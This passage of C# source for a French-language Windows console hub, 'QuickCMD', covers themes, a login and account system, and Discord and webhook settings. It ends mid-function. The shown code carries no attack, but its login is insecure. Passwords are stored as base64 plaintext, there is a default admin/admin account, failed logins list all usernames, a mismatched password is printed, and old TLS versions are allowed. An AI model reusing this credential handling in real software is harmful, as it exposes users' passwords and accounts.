using System;
using System.Collections.Generic;
using System.Data;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Net.WebSockets;
using System.Threading;
using System.Threading.Tasks;

namespace QuickCMD
{
    static class Program
    {
        [DllImport("kernel32.dll")] static extern IntPtr GetStdHandle(int n);
        [DllImport("kernel32.dll")] static extern bool SetConsoleTextAttribute(IntPtr h, ushort w);
        [DllImport("kernel32.dll")] static extern bool GetConsoleMode(IntPtr h, out uint m);
        [DllImport("kernel32.dll")] static extern bool SetConsoleMode(IntPtr h, uint m);
        [DllImport("kernel32.dll")] static extern bool AllocConsole();
        [DllImport("kernel32.dll")] static extern uint SetThreadExecutionState(uint es);
        const uint ES_CONTINUOUS=0x80000000, ES_SYSTEM_REQUIRED=0x00000001, ES_DISPLAY_REQUIRED=0x00000002;
        const int STD_OUTPUT_HANDLE = -11;
        const uint ENABLE_VIRTUAL_TERMINAL_PROCESSING = 0x0004;
        static IntPtr ch;
        static Random rng = new Random();
        static int curTheme = 0;
        static bool loggedIn = false;
        static string loggedUser = "";
        static string loggedRole = "user";
        static string accountsFile = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\QuickCMD_users.dat";
        static string[] accounts = new string[0];
        static string ollamaHost = "http://localhost:11434";
        static string ollamaModel = "llama3.2:1b";
        static string appDir = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\QuickCMD";
        static string pluginsDir = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\QuickCMD\\plugins";
        static string logDir = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData) + "\\QuickCMD\\logs";
        static bool apiRunning = false;
        static Thread apiThread;
        static bool discordBotRunning = false;
        static Thread discordBotThread;
        static string discordBotToken = "";
        static string discordBotPrefix = "!";
        static string discordBotOwnerId = "";
        static Thread discordThread;
        static bool discordRunning = false;
        static string discordClientId = "1508202050159251506";
        static string webhookUrl = "";
        static string discordBtn1L = "GitHub";
        static string discordBtn1U = "https://github.com/Mc4oiLeVrai/QuickCMD";
        static string discordBtn2L = "";
        static string discordBtn2U = "";
        static string autoUpdateUrl = "https://github.com/Mc4oiLeVrai/QuickCMD/releases/latest/download/QuickCMD.exe";
        static string versionUrl = "https://raw.githubusercontent.com/Mc4oiLeVrai/QuickCMD/main/version.txt";
        static string currentVersion = "5.0";
        static string bgPath = "";
        static ConsoleColor[,] bgPix;
        static int bgW, bgH;
 
        struct Theme { public string N; public ConsoleColor F, B, A, H; public byte cR, cG, cB; public bool custB; }
        static Theme[] themes = {
            new Theme{N="Cyberpunk",F=ConsoleColor.Magenta,B=ConsoleColor.Black,A=ConsoleColor.Cyan,H=ConsoleColor.White},
            new Theme{N="Matrix",F=ConsoleColor.Green,B=ConsoleColor.Black,A=ConsoleColor.DarkGreen,H=ConsoleColor.Gray},
            new Theme{N="Classic",F=ConsoleColor.Gray,B=ConsoleColor.DarkBlue,A=ConsoleColor.White,H=ConsoleColor.Cyan},
            new Theme{N="RGB",F=ConsoleColor.White,B=ConsoleColor.Black,A=ConsoleColor.Red,H=ConsoleColor.Yellow},
            new Theme{N="Kali",F=ConsoleColor.White,B=ConsoleColor.DarkRed,A=ConsoleColor.Red,H=ConsoleColor.Yellow},
            new Theme{N="Ocean",F=ConsoleColor.Cyan,B=ConsoleColor.DarkBlue,A=ConsoleColor.Blue,H=ConsoleColor.White},
            new Theme{N="Hacker",F=ConsoleColor.Green,B=ConsoleColor.Black,A=ConsoleColor.White,H=ConsoleColor.Yellow},
            new Theme{N="Military",F=ConsoleColor.Gray,B=ConsoleColor.DarkGreen,A=ConsoleColor.Green,H=ConsoleColor.Yellow},
        };

        static void Main(string[] a) {
            AllocConsole();
            ch = GetStdHandle(STD_OUTPUT_HANDLE); Console.CursorVisible = false; Console.Title = "QuickCMD Hub v6.0";
            ApplyTheme(themes[curTheme]); Console.Clear();
            uint mode; if(GetConsoleMode(ch,out mode)) SetConsoleMode(ch,mode|ENABLE_VIRTUAL_TERMINAL_PROCESSING);
            ServicePointManager.SecurityProtocol = (SecurityProtocolType)(3072 | 768 | 192); // TLS 1.2 + 1.1 + 1.0
            if (a.Length > 0 && a[0] == "/cmd") { LaunchPlainCMD(); return; }
            if (a.Length > 0) {
                LoadConfigs();
                string ar=a[0].ToLower();
                if(ar=="/hack"){ApplyTheme(themes[curTheme]);RunFakeScan();return;}
                if(ar=="/discord"){ApplyTheme(themes[curTheme]);RunDiscordRPC();return;}
                if(ar=="/quest"){ApplyTheme(themes[curTheme]);RunDiscordController();return;}
                if(ar=="/dino"){ApplyTheme(themes[curTheme]);RunDino();return;}
                if(ar=="/osint"){ApplyTheme(themes[curTheme]);RunOSINTUsername();return;}
                if(ar=="/matrix"){ApplyTheme(themes[curTheme]);RunMatrixRain();return;}
                if(ar=="/fps"){ApplyTheme(themes[curTheme]);RunFPSBoost();return;}
                if(ar=="/clean"){ApplyTheme(themes[curTheme]);RunCleanTemp();return;}
                if(ar=="/snake"){ApplyTheme(themes[curTheme]);RunSnake();return;}
                if(ar=="/info"){ApplyTheme(themes[curTheme]);RunPCInfo();return;}
            }
            if (a.Length > 1 && a[0] == "/theme") { int t; curTheme = int.TryParse(a[1], out t) && t >= 0 && t < themes.Length ? t : 0; }
            LoadConfigs();
            while (true) { ShowLogin(); if (!loggedIn) continue; ShowSplash(); MainMenuLoop(); }
        }

        // ===== LOGIN SYSTEM =====
        static void ShowLogin() {
            LoadAccounts();
            // Premier demarrage : aucun compte -> creer l'admin
            if(accounts.Length == 0 || (accounts.Length == 1 && accounts[0] == "")) {
                ShowFirstRun();
                return;
            }
            int tentatives = 0;
            while (tentatives < 3) {
                ApplyTheme(themes[curTheme]); Console.Clear(); loggedIn = false;
                ushort ac = ColorToAttr(themes[curTheme].A, ConsoleColor.Black);
                ushort hi = ColorToAttr(themes[curTheme].H, ConsoleColor.Black);
                string[] art = {"  ██████  ██    ██ ██  ██████  ██   ██ ███    ███ ██████",
                                " ██   ██  ██  ██  ██ ██       ██  ██  ████  ████ ██   ██",
                                " ██████    ████   ██ ██       █████   ██ ████ ██ ██   ██",
                                " ██   ██    ██    ██ ██       ██  ██  ██  ██  ██ ██   ██",
                                " ██████     ██    ██  ██████  ██   ██ ██      ██ ██████"};
                for (int i = 0; i < art.Length; i++) {
                    SetConsoleTextAttribute(ch, ac);
                    Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - art[i].Length) / 2), 2 + i);
                    Console.Write(art[i]); Thread.Sleep(80);
                }
                int bx = Math.Max(0, (Console.WindowWidth - BW) / 2);
                Console.SetCursorPosition(bx, 9);
                Console.ForegroundColor = ConsoleColor.DarkGray; Console.Write(D_TL+new string(D_H[0],BW-2)+D_TR); Re();
                Console.SetCursorPosition(bx, 10);
                Console.Write(D_V+"  SYSTEME SECURISE - IDENTIFICATION REQUISE"+new string(' ',BW-46)+D_V);
                Console.SetCursorPosition(bx, 11);
                Console.ForegroundColor = ConsoleColor.DarkGray; Console.Write(D_L+new string(D_H[0],BW-2)+D_R); Re();
                Console.SetCursorPosition(bx, 12);
                Console.Write(D_V+"  [C] Creer un compte  [ESC] Quitter"+new string(' ',BW-38)+D_V);
                Console.SetCursorPosition(bx, 13);
                Console.ForegroundColor = ConsoleColor.DarkGray; Console.Write(D_BL+new string(D_H[0],BW-2)+D_BR); Re();
                string user = "", pass = "";
                Console.SetCursorPosition(bx+2, 15);
                Console.Write(D_V+"  Utilisateur : ");
                Console.CursorVisible = true;
                user = Console.ReadLine();
                Console.CursorVisible = false;
                if(string.IsNullOrWhiteSpace(user)) { tentatives++; continue; }
                if(user.Trim().ToLower() == "c" && user.Trim().Length == 1) {
                    ShowCreateAccount(); LoadAccounts(); continue;
                }
                user = user.Trim();
                Console.SetCursorPosition(bx+2, 16);
                Console.Write(D_V+"  Mot de passe : ");
                ConsoleKeyInfo k;
                while (true) {
                    k = Console.ReadKey(true);
                    if (k.Key == ConsoleKey.Enter && pass.Length > 0) break;
                    if (k.Key == ConsoleKey.Escape) { Environment.Exit(0); }
                    if (k.Key == ConsoleKey.Backspace && pass.Length > 0) { pass = pass.Substring(0, pass.Length - 1); Console.Write("\b \b"); }
                    else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { pass += k.KeyChar; Console.Write("*"); }
                }
                if (CheckAccount(user, pass)) { loggedIn = true; loggedUser = user; return; }
                tentatives++;
                Console.SetCursorPosition(bx+2, 18);
                Console.ForegroundColor = ConsoleColor.Red; Console.Write(D_V+"  ACCES REFUSE - TENTATIVE "+tentatives+"/3"+new string(' ',BW-33)+D_V); Re();
                Console.SetCursorPosition(bx+2, 19);
                Console.ForegroundColor = ConsoleColor.DarkGray;
                string accts = "";
                foreach (string a in accounts) { string[] p = a.Split('|'); accts += (accts.Length>0?", ":"") + p[0]; }
                Console.Write(D_V+"  Comptes: "+accts+new string(' ',BW-13-accts.Length)+D_V); Re();
                Thread.Sleep(2000);
            }
            Console.Clear();
            Console.ForegroundColor = ConsoleColor.Red;
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 28) / 2), Console.WindowHeight / 2);
            Console.Write("SYSTEME VERROUILLE - TROIS ECHECS");
            Thread.Sleep(2000);
            Environment.Exit(1);
        }

        static void ShowFirstRun() {
            ApplyTheme(themes[curTheme]); Console.Clear(); loggedIn = false;
            ushort ac = ColorToAttr(themes[curTheme].A, ConsoleColor.Black);
            ushort hi = ColorToAttr(themes[curTheme].H, ConsoleColor.Black);
            string[] art = {"  ██████  ██    ██ ██  ██████  ██   ██ ███    ███ ██████",
                            " ██   ██  ██  ██  ██ ██       ██  ██  ████  ████ ██   ██",
                            " ██████    ████   ██ ██       █████   ██ ████ ██ ██   ██",
                            " ██   ██    ██    ██ ██       ██  ██  ██  ██  ██ ██   ██",
                            " ██████     ██    ██  ██████  ██   ██ ██      ██ ██████"};
            for (int i = 0; i < art.Length; i++) {
                SetConsoleTextAttribute(ch, ac);
                Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - art[i].Length) / 2), 2 + i);
                Console.Write(art[i]); Thread.Sleep(80);
            }
            SetConsoleTextAttribute(ch, hi);
            int bx2 = Math.Max(0, (Console.WindowWidth - BW) / 2);
            Console.SetCursorPosition(bx2, 9);
            Console.Write(D_TL+new string(D_H[0],BW-2)+D_TR);
            Console.SetCursorPosition(bx2, 10);
            Console.Write(D_V+"  BIENVENUE - PREMIERE CONNEXION"+new string(' ',BW-36)+D_V);
            Console.SetCursorPosition(bx2, 11);
            Console.Write(D_L+new string(D_H[0],BW-2)+D_R);
            Re();
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.SetCursorPosition(bx2+2, 13);
            Console.Write(D_V+"  Creez votre compte administrateur :"+new string(' ',BW-40)+D_V);
            Re();
            Console.SetCursorPosition(bx2+2, 15);
            Console.Write(D_V+"  Utilisateur : ");
            Console.CursorVisible = true;
            string user = Console.ReadLine();
            if(string.IsNullOrWhiteSpace(user)) user = "admin";
            Console.CursorVisible = false;
            Console.SetCursorPosition(bx2+2, 16);
            Console.Write(D_V+"  Mot de passe : ");
            string pass = "";
            ConsoleKeyInfo k;
            while (true) {
                k = Console.ReadKey(true);
                if (k.Key == ConsoleKey.Enter && pass.Length > 0) break;
                if (k.Key == ConsoleKey.Escape) { Environment.Exit(0); }
                if (k.Key == ConsoleKey.Backspace && pass.Length > 0) { pass = pass.Substring(0, pass.Length - 1); Console.Write("\b \b"); }
                else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { pass += k.KeyChar; Console.Write("*"); }
            }
            Console.SetCursorPosition(bx2+2, 17);
            Console.Write(D_V+"  Confirmer : ");
            string p2 = "";
            while (true) {
                k = Console.ReadKey(true);
                if (k.Key == ConsoleKey.Enter && p2.Length > 0) break;
                if (k.Key == ConsoleKey.Escape) { Environment.Exit(0); }
                if (k.Key == ConsoleKey.Backspace && p2.Length > 0) { p2 = p2.Substring(0, p2.Length - 1); Console.Write("\b \b"); }
                else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { p2 += k.KeyChar; Console.Write("*"); }
            }
            Console.WriteLine();
            if(pass != p2) {
                Console.SetCursorPosition(bx2+2, 19);
                Console.ForegroundColor = ConsoleColor.Red; Console.Write(D_V+"  Mots de passe differents. Utilisation de: "+pass+new string(' ',BW-55)+D_V); Re();
                Thread.Sleep(1500);
            }
            accounts = new string[] { user + "|" + pass + "|admin|" + DateTime.Now.ToString("yyyy-MM-dd") };
            SaveAccounts();
            loggedIn = true; loggedUser = user; loggedRole = "admin";
            Console.SetCursorPosition(bx2+2, 21);
            Console.ForegroundColor = ConsoleColor.Green; Console.Write("  "+D_V+"  Compte administrateur cree !"+new string(' ',BW-34)+D_V); Re();
            Thread.Sleep(1000);
        }

        static void ShowCreateAccount() {
            ApplyTheme(themes[curTheme]); Console.Clear();
            ushort ac = ColorToAttr(themes[curTheme].A, ConsoleColor.Black);
            ushort hi = ColorToAttr(themes[curTheme].H, ConsoleColor.Black);
            Console.ForegroundColor = ConsoleColor.Yellow;
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 5);
            Console.Write("CREER UN NOUVEAU COMPTE");
            Re();
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 7);
            Console.Write("Utilisateur : ");
            Console.CursorVisible = true;
            string user = Console.ReadLine();
            Console.CursorVisible = false;
            if(string.IsNullOrWhiteSpace(user)) return;
            if(AccountExists(user)) {
                Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 8);
                Console.ForegroundColor = ConsoleColor.Red; Console.Write("Deja existant."); Re();
                Thread.Sleep(1000); return;
            }
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 8);
            Console.Write("Mot de passe : ");
            string pass = "";
            ConsoleKeyInfo k;
            while (true) {
                k = Console.ReadKey(true);
                if (k.Key == ConsoleKey.Enter && pass.Length > 0) break;
                if (k.Key == ConsoleKey.Escape) return;
                if (k.Key == ConsoleKey.Backspace && pass.Length > 0) { pass = pass.Substring(0, pass.Length - 1); Console.Write("\b \b"); }
                else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { pass += k.KeyChar; Console.Write("*"); }
            }
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 9);
            Console.Write("Confirmer : ");
            string p2 = "";
            while (true) {
                k = Console.ReadKey(true);
                if (k.Key == ConsoleKey.Enter && p2.Length > 0) break;
                if (k.Key == ConsoleKey.Escape) return;
                if (k.Key == ConsoleKey.Backspace && p2.Length > 0) { p2 = p2.Substring(0, p2.Length - 1); Console.Write("\b \b"); }
                else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { p2 += k.KeyChar; Console.Write("*"); }
            }
            Console.WriteLine();
            if(pass != p2) {
                Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 11);
                Console.ForegroundColor = ConsoleColor.Red; Console.Write("Mots de passe differents."); Re();
                Thread.Sleep(1000); return;
            }
            AddAccount(user, pass);
            Console.SetCursorPosition(Math.Max(0, (Console.WindowWidth - 30) / 2), 11);
            Console.ForegroundColor = ConsoleColor.Green; Console.Write("Compte " + user + " cree !"); Re();
            Thread.Sleep(1000);
        }

        static void LoadAccounts() {
            if (!File.Exists(accountsFile)) {
                accounts = new string[] { "admin|admin|admin|" + DateTime.Now.ToString("yyyy-MM-dd") };
                CreateAccountFile();
                return;
            }
            try {
                string[] lines = File.ReadAllLines(accountsFile, Encoding.UTF8);
                List<string> list = new List<string>();
                foreach (string l in lines) {
                    if (!string.IsNullOrWhiteSpace(l)) {
                        try { string dec = Encoding.UTF8.GetString(Convert.FromBase64String(l.Trim())); list.Add(dec); } catch { }
                    }
                }
                bool migrated = false;
                for (int i = 0; i < list.Count; i++) {
                    string[] parts = list[i].Split('|');
                    if (parts.Length == 2) {
                        if (parts[0] == "admin") list[i] = parts[0] + "|" + parts[1] + "|admin|" + DateTime.Now.ToString("yyyy-MM-dd");
                        else list[i] = parts[0] + "|" + parts[1] + "|user|" + DateTime.Now.ToString("yyyy-MM-dd");
                        migrated = true;
                    }
                }
                accounts = list.ToArray();
                if (accounts.Length == 0) { accounts = new string[] { "admin|admin|admin|" + DateTime.Now.ToString("yyyy-MM-dd") }; SaveAccounts(); }
                else if (migrated) SaveAccounts();
            } catch { accounts = new string[] { "admin|admin|admin|" + DateTime.Now.ToString("yyyy-MM-dd") }; SaveAccounts(); }
        }

        static void LoadConfigs() {
            string cidFile=appDir+"\\discord_id.txt";
            if(File.Exists(cidFile)) {
                try { string c=File.ReadAllText(cidFile).Trim(); if(c.Length>0) discordClientId=c; } catch {}
            }
            string whFile=appDir+"\\webhook.txt";
            if(File.Exists(whFile)) {
                try { string w=File.ReadAllText(whFile).Trim(); if(w.Length>0) webhookUrl=w; } catch {}
            }
            string btnFile=appDir+"\\discord_buttons.txt";
            if(File.Exists(btnFile)) {
                try {
                    string[] parts=File.ReadAllText(btnFile).Trim().Split('|');
                    if(parts.Length>=4) {
                        discordBtn1L=parts[0]; discordBtn1U=parts[1];
                        discordBtn2L=parts[2]; discordBtn2U=parts[3];
                    }
                } catch {}
            }
            string botFile=appDir+"\\bot_config.txt";
            if(File.Exists(botFile)) {
                try {
                    string[] parts=File.ReadAllText(botFile).Trim().Split('|');
                    if(parts.Length>=1) discordBotToken=parts[0];
                    if(parts.Length>=2) discordBotPrefix=parts[1];
                    if(parts.Length>=3) discordBotOwnerId=parts[2];
                } catch {}
            }
        }

        static void SaveDiscordButtons() {
            try {
                if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                File.WriteAllText(appDir+"\\discord_buttons.txt",
                    discordBtn1L+"|"+discordBtn1U+"|"+discordBtn2L+"|"+discordBtn2U);
            } catch {}
        }

        static void SaveWebhookUrl() {
            try {
                if(!Directory.Exists(appDir)) Directory.CreateDirectory(appDir);
                File.WriteAllText(appDir+"\\webhook.txt", webhookUrl);
            } catch {}
        }

        static void SaveAccounts() {
            try {
                List<string> lines = new List<string>();
                foreach (string a in accounts) lines.Add(Convert.ToBase64String(Encoding.UTF8.GetBytes(a)));
                File.WriteAllLines(accountsFile, lines.ToArray(), Encoding.UTF8);
            } catch (Exception ex) {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine("\n  ERREUR sauvegarde comptes: " + ex.Message);
                Re(); Console.ReadKey(true);
            }
        }

        static void CreateAccountFile() { SaveAccounts(); }

        static bool CheckAccount(string user, string pass) {
            foreach (string a in accounts) {
                string[] parts = a.Split('|');
                if (parts.Length >= 2 && parts[0] == user && parts[1] == pass) {
                    loggedRole = (parts.Length >= 3 && parts[2] == "admin") ? "admin" : "user";
                    return true;
                }
            }
            return false;
        }

        static void AddAccount(string user, string pass) {
            List<string> list = new List<string>(accounts);
            list.Add(user + "|" + pass + "|user|" + DateTime.Now.ToString("yyyy-MM-dd"));
            accounts = list.ToArray();
            SaveAccounts();
        }

        static bool AccountExists(string user) {
            foreach (string a in accounts) {
                string[] parts = a.Split('|');
                if (parts.Length >= 1 && parts[0] == user) return true;
            }
            return false;
        }

        static void RemoveAccount(string user) {
            List<string> list = new List<string>();
            foreach (string a in accounts) {
                string[] parts = a.Split('|');
                if (parts.Length >= 1 && parts[0] != user) list.Add(a);
            }
            accounts = list.ToArray();
            SaveAccounts();
        }

        static void ManageAccounts() {
            while (true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("GESTION COMPTES");
                Console.WriteLine("  Utilisateurs enregistres :\n");
                foreach (string a in accounts) {
                    string[] p = a.Split('|');
                    string role = (p.Length >= 3 && p[2] == "admin") ? "ADMIN" : "user";
                    string date = (p.Length >= 4) ? p[3] : "?";
                    Console.WriteLine("    " + p[0] + "  [" + role + "]  Cree: " + date);
                }
                Console.WriteLine("\n  [1] Creer un compte (user)\n  [2] Changer mot de passe\n  [3] Supprimer un compte\n  [4] Afficher la liste brute\n  [5] Promouvoir en ADMIN\n  [6] Retrograder en user\n  [0] Retour\n");
                string s = Console.ReadLine();
                if (s == "0") return;
                if (s == "1") {
                    Console.Write("  Nouvel utilisateur: "); string u = Console.ReadLine();
                    if (string.IsNullOrWhiteSpace(u)) continue;
                    if (AccountExists(u)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Deja existant."); Re(); Any(); continue; }
                    Console.Write("  Mot de passe: "); string p = "";
                    ConsoleKeyInfo k;
                    while (true) { k = Console.ReadKey(true); if (k.Key == ConsoleKey.Enter && p.Length > 0) break; if (k.Key == ConsoleKey.Escape) break; if (k.Key == ConsoleKey.Backspace && p.Length > 0) { p = p.Substring(0, p.Length - 1); Console.Write("\b \b"); } else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { p += k.KeyChar; Console.Write("*"); } }
                    if (p.Length == 0) continue;
                    Console.WriteLine();
                    Console.Write("  Confirmer: "); string p2 = "";
                    while (true) { k = Console.ReadKey(true); if (k.Key == ConsoleKey.Enter && p2.Length > 0) break; if (k.Key == ConsoleKey.Escape) break; if (k.Key == ConsoleKey.Backspace && p2.Length > 0) { p2 = p2.Substring(0, p2.Length - 1); Console.Write("\b \b"); } else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { p2 += k.KeyChar; Console.Write("*"); } }
                    Console.WriteLine();
                    if (p != p2) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Mots de passe differents."); Re(); Any(); continue; }
                    AddAccount(u, p);
                    Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  Compte " + u + " cree !"); Re();
                } else if (s == "2") {
                    Console.Write("  Utilisateur: "); string u = Console.ReadLine();
                    if (!AccountExists(u)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Introuvable."); Re(); Any(); continue; }
                    Console.Write("  Ancien mot de passe: "); string old = "";
                    ConsoleKeyInfo k;
                    while (true) { k = Console.ReadKey(true); if (k.Key == ConsoleKey.Enter && old.Length > 0) break; if (k.Key == ConsoleKey.Escape) break; if (k.Key == ConsoleKey.Backspace && old.Length > 0) { old = old.Substring(0, old.Length - 1); Console.Write("\b \b"); } else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { old += k.KeyChar; Console.Write("*"); } }
                    Console.WriteLine();
                    if (!CheckAccount(u, old)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Ancien mot de passe incorrect."); Re(); Any(); continue; }
                    Console.Write("  Nouveau mot de passe: "); string np = "";
                    while (true) { k = Console.ReadKey(true); if (k.Key == ConsoleKey.Enter && np.Length > 0) break; if (k.Key == ConsoleKey.Escape) break; if (k.Key == ConsoleKey.Backspace && np.Length > 0) { np = np.Substring(0, np.Length - 1); Console.Write("\b \b"); } else if (k.Key != ConsoleKey.Backspace && k.KeyChar >= 32 && k.KeyChar <= 126) { np += k.KeyChar; Console.Write("*"); } }
                    Console.WriteLine();
                    RemoveAccount(u); AddAccount(u, np);
                    Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  Mot de passe change."); Re();
                } else if (s == "3") {
                    Console.Write("  Utilisateur a supprimer: "); string u = Console.ReadLine();
                    if (!AccountExists(u)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Introuvable."); Re(); Any(); continue; }
                    RemoveAccount(u);
                    Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  Compte supprime."); Re();
                } else if (s == "4") {
                    Console.WriteLine("\n  Fichier: " + accountsFile);
                    try { Console.WriteLine("  Contenu: " + File.ReadAllText(accountsFile, Encoding.UTF8)); } catch { Console.WriteLine("  Erreur lecture."); }
                    Any();
                } else if (s == "5") {
                    Console.Write("  Utilisateur a promouvoir ADMIN: "); string u = Console.ReadLine();
                    if (!AccountExists(u)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Introuvable."); Re(); Any(); continue; }
                    SetAccountRole(u, "admin");
                    Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  Compte " + u + " promu ADMIN !"); Re(); Any();
                } else if (s == "6") {
                    Console.Write("  Utilisateur a retrograder: "); string u = Console.ReadLine();
                    if (!AccountExists(u)) { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Introuvable."); Re(); Any(); continue; }
                    if (u == "admin") { Console.ForegroundColor = ConsoleColor.Red; Console.WriteLine("  Impossible de retrograder admin."); Re(); Any(); continue; }
                    SetAccountRole(u, "user");
                    Console.ForegroundColor = ConsoleColor.Green; Console.WriteLine("  Compte " + u + " retrograde en user."); Re(); Any();
                }
            }
        }

        static void SetAccountRole(string user, string role) {
            List<string> list = new List<string>();
            foreach (string a in accounts) {
                string[] parts = a.Split('|');
                if (parts[0] == user) {
                    string date = (parts.Length >= 4) ? parts[3] : DateTime.Now.ToString("yyyy-MM-dd");
                    list.Add(parts[0] + "|" + parts[1] + "|" + role + "|" + date);
                } else list.Add(a);
            }
            accounts = list.ToArray();
            SaveAccounts();
        }

        // ===== SPLASH =====
        static void ShowSplash() {
            if (!loggedIn) return;
            ApplyTheme(themes[curTheme]); Console.Clear();
            string[] art = {
                @"   ___        _      ___ ___  __  __ ____  ",
                @"  / _ \ _   _(_) ___| _ )   \|  \/  |  _ \ ",
                @" | | | | | | | |/ __| _ \ |) | |\/| | | | |",
                @" | |_| | |_| | | (__| __/ __/| |  | | |_| |",
                @"  \__\_\\__,_|_|\___|_| |___||_|  |_|____/ ",
                @"                Hub v6.0                    "
            };
            ushort ac = ColorToAttr(themes[curTheme].A, ConsoleColor.Black);
            ushort n = ColorToAttr(themes[curTheme].F, ConsoleColor.Black);
            int sx = Math.Max(0, (Console.WindowWidth - BW) / 2);
            Console.SetCursorPosition(sx, 1);
            Console.Write(D_TL+new string(D_H[0],BW-2)+D_TR);
            for (int i = 0; i < art.Length; i++) {
                Console.SetCursorPosition(sx, 2 + i);
                Console.Write(D_V);
                SetConsoleTextAttribute(ch, i < 5 ? ac : n);
                Console.Write("  "+art[i].TrimEnd()+new string(' ',BW-4-art[i].TrimEnd().Length));
                SetConsoleTextAttribute(ch, n);
                Console.Write(D_V);
            }
            Console.SetCursorPosition(sx, 2 + art.Length);
            Console.Write(D_BL+new string(D_H[0],BW-2)+D_BR);
            PlayMelody(new int[]{262,294,330,349,392,440,494,523},70);
            Console.SetCursorPosition(0, Console.WindowHeight - 1);
            SetConsoleTextAttribute(ch, ColorToAttr(ConsoleColor.DarkGray, ConsoleColor.Black));
            Console.Write(" Appuyez sur ENTER... ");
            Console.CursorVisible = false;
            while (Console.ReadKey(true).Key != ConsoleKey.Enter) { }
        }

        static void PlayMelody(int[] f, int ms) { try { foreach (int x in f) Console.Beep(x, ms); } catch { } }
        static void PlayBeep(int c) { for (int i = 0; i < c; i++) { try { Console.Beep(rng.Next(200,2000), rng.Next(50,200)); } catch { } Thread.Sleep(rng.Next(30,100)); } }

        static ushort ColorToAttr(ConsoleColor f, ConsoleColor b) { return (ushort)((int)f|((int)b<<4)); }
        static void ApplyTheme(Theme t) { Console.ForegroundColor=t.F; if(t.custB) VTBack(t.cR,t.cG,t.cB); else Console.BackgroundColor=t.B; Console.Clear(); if(bgPix!=null) DrawBG(); Console.SetCursorPosition(0,0); }
        static void Acc() { Console.ForegroundColor=themes[curTheme].A; }
        static void Hi() { Console.ForegroundColor=themes[curTheme].H; }
        static void Re() { Console.ForegroundColor=themes[curTheme].F; if(themes[curTheme].custB) VTBack(themes[curTheme].cR,themes[curTheme].cG,themes[curTheme].cB); else Console.BackgroundColor=themes[curTheme].B; }
        static void VTBack(byte r,byte g,byte b) { Console.Write("\x1b[48;2;"+r+";"+g+";"+b+"m"); }
        static void DrawBG() { int mw=Math.Min(bgW,Console.WindowWidth),mh=Math.Min(bgH,Console.WindowHeight); ConsoleColor lc=Console.BackgroundColor; for(int y=0;y<mh;y++) { Console.SetCursorPosition(0,y); for(int x=0;x<mw;x++) { if(bgPix[y,x]!=lc) { Console.BackgroundColor=bgPix[y,x]; lc=bgPix[y,x]; } Console.Write(' '); } } }

        static void MainMenuLoop() {
            string[] adminItems = { "Systeme & Gaming", "Reseau & Internet", "Securite", "Fun / Cyber / Jeux", "Dev & Minecraft",
                               "IA / Assistant", "Cyberpunk", "Toolbox", "USB / Portable", "Reseau Fun", "Creatifs / Sims",
                               "Extensions & Avance", "OSINT / Renseignement", "Themes", "A propos" };
            string[] userItems = { "Systeme & Gaming", "Reseau & Internet", "Fun / Cyber / Jeux", "Dev & Minecraft",
                               "IA / Assistant", "Cyberpunk", "Toolbox", "USB / Portable", "Reseau Fun",
                               "OSINT / Renseignement", "Creatifs / Sims", "Themes", "A propos" };
            string[] items = (loggedRole == "admin") ? adminItems : userItems;
            int sel = 0;
            while (true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("QUICKCMD HUB v6.0"+(loggedRole=="admin"?"":" [MODE INVITE]"));
                Console.WriteLine();
                for (int i = 0; i < items.Length; i++) {
                    string part = (i == sel) ? " >> " : " " + (i < 9 ? " " : "") + (i+1) + ".";
                    string pad = new string(' ', BW - 8 - items[i].Length);
                    Console.Write("  " + D_V);
                    if (i == sel) { Acc(); Console.Write(" >> "); Hi(); Console.Write(items[i] + pad); Re(); }
                    else { Console.ForegroundColor = ConsoleColor.DarkGray; Console.Write(part); Console.ForegroundColor = themes[curTheme].F; Console.Write(items[i] + pad); }
                    Console.WriteLine(D_V);
                }
